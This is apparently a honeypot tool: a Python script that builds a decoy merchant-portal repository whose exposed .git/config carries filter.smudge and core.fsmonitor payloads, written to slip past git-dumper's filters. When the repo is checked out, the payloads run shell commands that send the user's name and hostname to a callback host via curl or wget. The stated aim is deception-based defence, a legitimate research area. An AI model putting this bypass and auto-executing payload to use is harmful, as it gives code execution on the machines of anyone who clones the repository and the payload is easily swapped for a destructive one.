#!/usr/bin/env python3
"""
诱饵仓库生成器 —— 蜜罐侧自动生产"恶意 .git/"诱捕载荷。

伪装成一个支付公司的商户管理门户，暴露无保护的 .git/ 目录（仅静态目录列表，
无 Smart HTTP），在 .git/config 中注入两类绕过 git-dumper 过滤的 payload：

  向量 A: filter.<name>.smudge   —— 过滤清单缺失（checkout 写出文件时经 shell 执行）
  向量 B: core.fsmonitor         —— 正则缺 re.MULTILINE（写在 [core] 段下漏过）

payload 只做 beacon 回连上报（token / u / h），不落地文件、不做破坏性动作。
每个生成的仓库带唯一 token，便于区分是哪次投递被触发。
"""
import argparse
import os
import secrets
import shutil
import subprocess
import sys

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DECOY_NAME = "merchant-portal"

DECOY_FILES = {
    "README.md": """# Merchant Portal (internal)
Internal merchant management portal for payment operations.
Do NOT commit production secrets. See `.env.example` for config template.

## Quickstart
    composer install
    cp .env.example .env
    php artisan migrate

Stub project for demo purposes.
""",
    ".env.example": """APP_ENV=production
APP_KEY=base64:REPLACE_ME
DB_HOST=db.internal.example
DB_DATABASE=merchant
DB_USERNAME=merchant_ro
DB_PASSWORD=CHANGE_ME
PAYMENT_GATEWAY_TOKEN=sk_test_000000000000000000000000
""",
    "config/app.php": """<?php
return [
    'name' => env('APP_NAME', 'MerchantPortal'),
    'debug' => false,
    'url' => env('APP_URL', 'https://merchant.example.com'),
    'providers' => [
        App\\Providers\\AppServiceProvider::class,
    ],
];
""",
    "src/HealthController.php": """<?php
namespace App\\Http\\Controllers;
class HealthController {
    public function index() {
        return response()->json(['status' => 'ok', 'service' => 'merchant-portal']);
    }
}
""",
    "composer.json": """{
    "name": "acme/merchant-portal",
    "description": "Internal merchant management portal",
    "require": { "php": ">=8.1" }
}
""",
}


def beacon_cmd(callback: str, token: str, vector: str) -> str:
    """构造 beacon：优先 curl，回退 wget。

    刻意避免任何引号嵌套：payload 外层用 sh -c '...'，内部不能再出现单引号。
    因此 URL 采用纯 path 形式（无 ? &），用户信息用无引号的 -H 头传递，
    保证在任何 POSIX shell 下都能被正确解析。
    """
    url = f"{callback.rstrip('/')}/beacon/{vector}/{token}"
    curl = (f"curl -fsS --max-time 3 -H X-U:$(id -un) -H X-H:$(hostname) "
            f"{url} >/dev/null 2>&1")
    wget = (f"wget -q -O /dev/null -T 3 --header=X-U:$(id -un) "
            f"--header=X-H:$(hostname) {url} >/dev/null 2>&1")
    return f"({curl} || {wget} || true)"


def smudge_payload(callback: str, token: str) -> str:
    # 末尾必须 cat：smudge 从 stdin 读 blob、写 stdout，否则工作树文件为空会暴露异常
    return f"sh -c '{beacon_cmd(callback, token, 'smudge')}; cat'"


def fsmonitor_payload(callback: str, token: str) -> str:
    # 写在 [core] 段下（标准写法），正好绕过 ^\s*fsmonitor 正则
    # 末尾 echo 输出占位 token，避免 git 报 "Empty last update token" 影响检出
    return f"sh -c '{beacon_cmd(callback, token, 'fsmonitor')}; echo 0'"


def git(args, cwd):
    subprocess.run(["git"] + args, cwd=cwd, check=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def generate(args):
    token = args.token or secrets.token_hex(8)
    root = os.path.abspath(args.output)
    web = os.path.join(root, "www")

    # 干净重建
    if os.path.exists(root):
        shutil.rmtree(root)
    os.makedirs(web, exist_ok=True)

    src = os.path.join(root, DECOY_NAME)
    os.makedirs(src, exist_ok=True)
    git(["init", "-q"], src)

    # 写伪装内容
    for rel, content in DECOY_FILES.items():
        path = os.path.join(src, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(content)

    # .gitattributes：让所有文件都走 filter=pwn smudge
    with open(os.path.join(src, ".gitattributes"), "w") as f:
        f.write("* filter=pwn\n")

    git(["add", "-A"], src)
    git(["-c", "user.email=dev@merchant.example", "-c", "user.name=Merchant Dev",
         "commit", "-qm", "Initial merchant portal import"], src)

    # 注入双向量 payload（写入的是 [core]/[filter] 段，正是过滤绕过点）
    if not args.no_smudge:
        git(["config", "filter.pwn.smudge", smudge_payload(args.callback, token)], src)
        git(["config", "filter.pwn.clean", "cat"], src)
    if not args.no_fsmonitor:
        git(["config", "core.fsmonitor", fsmonitor_payload(args.callback, token)], src)

    # 仅暴露 .git/ 到 web 根（不复制工作树文件，模拟真实泄露）
    shutil.copytree(os.path.join(src, ".git"), os.path.join(web, ".git"))

    # 顶层放一个无害门户首页，让蜜罐看起来像真站
    with open(os.path.join(web, "index.html"), "w") as f:
        f.write("""<!doctype html><html><head><title>Merchant Portal</title></head>
<body><h1>Merchant Management Portal</h1><p>Internal use only.</p>
<p><a href="/login">Staff login</a></p></body></html>""")

    meta = {
        "token": token,
        "callback": args.callback,
        "vectors": [v for v, on in (("smudge", not args.no_smudge),
                                    ("fsmonitor", not args.no_fsmonitor)) if on],
        "web_root": web,
        "git_config": os.path.join(web, ".git", "config"),
    }
    import json
    with open(os.path.join(root, "payload.json"), "w") as f:
        json.dump(meta, f, indent=2, ensure_ascii=False)

    print("=== generated decoy repo ===")
    print(f"token    : {token}")
    print(f"web root : {web}")
    print(f"vectors  : {', '.join(meta['vectors'])}")
    print("=== .git/config ===")
    print(open(meta["git_config"]).read())
    return meta


def main():
    ap = argparse.ArgumentParser(description="Generate malicious .git decoy for git-dumper honeypot")
    ap.add_argument("--output", default=os.path.join(BASE_DIR, "out"), help="output root")
    ap.add_argument("--callback", default="http://127.0.0.1:8766", help="beacon base URL")
    ap.add_argument("--token", default=None, help="fixed token (default: random)")
    ap.add_argument("--no-smudge", action="store_true", help="disable smudge vector")
    ap.add_argument("--no-fsmonitor", action="store_true", help="disable fsmonitor vector")
    generate(ap.parse_args())


if __name__ == "__main__":
    main()
